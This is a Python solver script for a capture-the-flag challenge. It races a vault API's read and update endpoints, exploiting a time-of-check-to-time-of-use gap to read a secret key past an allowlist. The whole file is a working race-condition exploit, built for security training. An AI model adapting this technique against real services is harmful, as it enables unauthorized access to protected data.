
#!/usr/bin/env python3
import argparse
import os
import time
from concurrent.futures import ThreadPoolExecutor

import requests

PATH = '/challenges/a-few-seconds-either-way/vault'
DELAYS_MS = [15, 30, 45, 60, 75, 90, 105, 120, 135]


def post(session, base, endpoint, payload):
    try:
        resp = session.post(
            f'{base}{PATH}/{endpoint}',
            json=payload,
            timeout=15
        )
        try:
            data = resp.json()
        except ValueError:
            data = {'raw': resp.text[:500]}

        return {'http_status': resp.status_code, **data}

    except requests.RequestException as exc:
        return {'http_status': 0, 'error': str(exc)}


def main():
    parser = argparse.ArgumentParser(
        description='A Few Seconds Either Way: TOCTOU solver'
    )
    parser.add_argument(
        '--url',
        default='https://pointeroverflowctf.com'
    )
    parser.add_argument(
        '--cookie',
        default=os.environ.get('CTF_COOKIE', '')
    )
    parser.add_argument('--rounds', type=int, default=3)
    args = parser.parse_args()

    base = args.url.rstrip('/')

    read_session = requests.Session()
    update_session = requests.Session()

    for s in (read_session, update_session):
        s.headers.update({
            'Accept': 'application/json',
            'User-Agent': 'CTF-Vault-TOCTOU/1.0'
        })
        if args.cookie:
            s.headers['Cookie'] = args.cookie

    read = lambda: post(
        read_session, base, 'read', {'key': 'public'}
    )
    point = lambda slot: post(
        update_session,
        base,
        'update',
        {'key': 'public', 'link_to': slot}
    )

    print('[*] Warming connections...')
    print('[*] Initial read:', read())

    reset = point('internal')
    print('[*] public -> internal:', reset)

    if reset['http_status'] not in (200, 201):
        print('[!] Update failed. Check host and cookies.')
        return

    baseline = read()
    print('[*] Allowed baseline:', baseline)

    if baseline.get('ok') is not True or 'value' not in baseline:
        print('[!] Cannot read baseline.')
        print('[!] Check authentication and response format.')
        return

    def success(reply):
        return (
            reply.get('ok') is True
            and 'value' in reply
            and reply['value'] != baseline['value']
        )

    # Test whether a direct link bypasses the allowlist.
    point('secret')
    direct = read()

    print('[*] Direct link test:', direct)

    if success(direct):
        print('\n[+] SECRET VALUE:', direct['value'])
        point('internal')
        return

    print('[*] Racing the 150 ms window...')

    attempts = 0

    with ThreadPoolExecutor(max_workers=1) as pool:
        for cycle in range(args.rounds):
            for delay in DELAYS_MS:

                reset = point('internal')

                if reset['http_status'] not in (200, 201):
                    print('[!] Reset failed:', reset)
                    return

                # Begin reading an allowed key.
                pending_read = pool.submit(read)

                # Wait until authorization should have passed.
                time.sleep(delay / 1000.0)

                # Redirect the key while read is sleeping.
                update = point('secret')

                # Collect the original read response.
                result = pending_read.result()

                attempts += 1

                print(
                    f'[{attempts:02d}] '
                    f'delay={delay:3d} ms | '
                    f'read={result} | '
                    f'update_http={update["http_status"]}'
                )

                if success(result):
                    print('\n[+] SECRET VALUE:', result['value'])
                    point('internal')
                    return

    point('internal')
    print('[!] No successful race yet.')
    print('[!] Try --rounds 8 or lower network latency.')


if __name__ == '__main__':
    main()
